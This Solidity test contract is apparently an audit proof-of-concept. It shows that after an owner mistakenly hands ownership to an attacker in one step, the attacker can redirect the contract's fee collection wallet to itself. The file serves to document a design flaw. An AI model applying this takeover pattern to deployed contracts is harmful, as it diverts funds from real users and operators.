// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Legitimate owner mistakenly transfers ownership to attacker (single-step).
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "ownership not transferred");

        // Attacker now exercises onlyOwner configuration power.
        bytes memory data = abi.encodeWithSignature("setFeeCollectionWalletAddress(address)", attacker);
        bool ok = _bypass("attackerHijacksFeeWallet", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not hijacked");
    }
}

